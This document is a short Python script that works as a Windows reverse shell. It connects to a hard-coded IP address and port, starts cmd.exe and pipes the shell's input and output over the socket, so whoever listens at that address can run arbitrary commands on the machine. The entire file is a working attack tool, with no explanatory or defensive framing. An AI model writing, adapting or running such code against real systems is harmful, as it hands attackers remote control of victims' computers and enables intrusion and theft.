import socket
import subprocess
import threading


def connect_back():
  ip = "192.168.178.118"
  port = 33413

  # Create socket connection
  s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
  try:
    s.connect((ip, port))
  except Exception:
    return

  # Start cmd.exe with redirected pipes
  p = subprocess.Popen(
      ["cmd.exe"],
      stdin=subprocess.PIPE,
      stdout=subprocess.PIPE,
      stderr=subprocess.PIPE,
      shell=True,
  )

  # Thread to read output from cmd and send it over the socket
  def read_output():
    while True:
      data = p.stdout.read(1)
      if not data:
        break
      try:
        s.send(data)
      except Exception:
        break

  # Thread to read error output and send it over the socket
  def read_error():
    while True:
      data = p.stderr.read(1)
      if not data:
        break
      try:
        s.send(data)
      except Exception:
        break

  # Start background threads for reading streams
  threading.Thread(target=read_output, daemon=True).start()
  threading.Thread(target=read_error, daemon=True).start()

  # Main loop reads from socket and writes to cmd.exe's stdin
  try:
    while True:
      cmd = s.recv(1024)
      if not cmd:
        break
      p.stdin.write(cmd)
      p.stdin.flush()
  except Exception:
    pass
  finally:
    s.close()
    p.terminate()


if __name__ == "__main__":
  connect_back()